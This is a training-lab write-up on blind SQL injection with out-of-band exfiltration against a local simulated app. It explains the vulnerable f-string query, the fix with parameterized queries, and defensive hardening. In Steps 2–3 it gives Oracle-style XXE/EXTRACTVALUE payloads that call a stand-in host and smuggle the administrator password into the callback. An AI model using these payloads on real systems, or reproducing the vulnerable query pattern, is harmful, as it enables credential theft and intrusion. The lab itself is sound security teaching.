# Blind SQL injection with out-of-band data exfiltration

## 1. Origin and objective

This lab follows the [PortSwigger lab](https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band-data-exfiltration). The analytics response hides query results. The objective is to make a callback carry the administrator password, read it in the local interaction log, then log in as administrator.

The local collector simulates an OOB event; it does not make real DNS requests or replace Burp Collaborator.

## 2. Build and access

Run from this lab directory:

```powershell
docker compose up --build -d
```

Open `http://localhost:8503`. The callback inbox is `http://localhost:8503/interactions.php`. Stop this lab here with `docker compose down`.

## 3. Source analysis and root cause

| Stage | Local source and effect |
| --- | --- |
| Untrusted source | `request.cookies.get("TrackingId", "demo")` in [app/app.py](app/app.py): the client controls the analytics cookie. |
| Transformation | `unquote_plus()` decodes it; a SQL f-string inserts it into the analytics query. |
| SQL sink | The cookie can close the expected SQL string and add a subquery. |
| OOB sink | The local adapter recognizes `EXTRACTVALUE` and `XMLTYPE`, extracts the callback host, then asynchronously appends an interaction. |
| Secret source | A recognized subquery for administrator password causes the simulator to prefix that password to the recorded host. |
| Final objective | `/login` checks the recovered password and sets the solved state. |

The actual PortSwigger environment uses database-specific XML/OOB behavior. This local code models the flow in Python instead of running Oracle. A fixed callback proves interaction; a callback containing a database value demonstrates exfiltration.

The following excerpt is from the local `visit()` handler. Markers distinguish the untrusted source, vulnerable query construction, and simulated OOB sink:

```python
tracking = unquote_plus(request.cookies.get("TrackingId", "demo"))  # [1]
query = f"SELECT tracking_id FROM analytics WHERE tracking_id = '{tracking}'"  # [2]

if MODE in {"oob", "oob-exfil"}:
    domains = re.findall(
        r"(?:[A-Za-z0-9-]+\.)+(?:local|net|test|com)", tracking, re.I
    )                                                               # [3]
    if domains and "EXTRACTVALUE" in query.upper() and "XMLTYPE" in query.upper():
        hostname = domains[-1]
        if MODE == "oob-exfil" and re.search(
            r"SELECT\s+password\s+FROM\s+users\s+WHERE\s+username",
            query,
            re.I,
        ):
            hostname = f"{ADMIN_PASSWORD}.{hostname}"               # [4]

        async def record_interaction() -> None:
            global SOLVED
            await asyncio.sleep(0.15)
            INTERACTIONS.append({"type": "DNS lookup", "host": hostname})
            if MODE == "oob":
                SOLVED = True

        asyncio.create_task(record_interaction())                    # [5]
```

1. `TrackingId` is a client-controlled cookie and is URL-decoded before use.
2. The f-string inserts the cookie into SQL syntax. In a real database-backed application, this is the SQL injection boundary.
3. The local adapter recognizes a callback hostname and the XML/OOB expression; it does not execute Oracle SQL or make a real DNS request.
4. In exfiltration mode, the simulator models a password-selecting subquery by prefixing its seeded administrator password to the hostname.
5. The collector records the modeled interaction asynchronously. This is a simulation of the consequence, not the real SQL/XML execution sink.

```mermaid
flowchart LR
    A["TrackingId cookie"] --> B["Decode and concatenate into SQL"]
    B --> C["Injected expression reads password"]
    C --> D["Build callback hostname"]
    D --> E["OOB interaction log"]
    E --> F["Administrator login"]
```

## 4. Reproduce the lab

### Step 1 — Establish a baseline

Send `GET /` through Burp and note the `TrackingId` cookie. A regular value produces the ordinary response and no visible query result.

### Step 2 — Confirm the OOB channel

Use a unique Collaborator domain in the official lab. The local model accepts this Oracle-style probe shape:

```text
x' UNION SELECT EXTRACTVALUE(xmltype('<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://probe.oob-test.local/">%remote;]>'),'/l') FROM dual--
```

The quote closes the cookie string; the XML external entity references the host; `XMLTYPE` parses the entity-bearing XML; and `EXTRACTVALUE` forces evaluation. This step proves only that a callback can occur.

### Step 3 — Ask the simulated query to read the target secret

Send this URL-encoded cookie value in Repeater:

```text
x' UNION SELECT EXTRACTVALUE(xmltype('<!DOCTYPE root [<!ENTITY % remote SYSTEM "http://probe.oob-test.local/">%remote;]>'),'/l') FROM dual WHERE (SELECT password FROM users WHERE username='administrator') IS NOT NULL--
```

The subquery identifies the sensitive row and column. In the local model, the interaction log shows the seeded password in a hostname label. The exact payload syntax is database-dependent; this local probe is aligned to the simulator's recognized expression.

### Step 4 — Complete the objective

Log in as `administrator` with the captured password. The lab is solved on successful login, not merely on callback receipt.

## 5. Safe fix

Use a parameterized query so the cookie remains data:

```python
cursor.execute(
    "SELECT tracking_id FROM analytics WHERE tracking_id = %s",
    (tracking_id,),
)
```

Also restrict the analytics database role, remove unnecessary XML/network features, and limit database egress.

## 6. Conclusion

An attacker-controlled cookie reaches dynamic SQL and can trigger an outbound interaction. Placing a secret in the callback hostname turns a blind injection into an exfiltration channel even when the HTTP response stays unchanged.
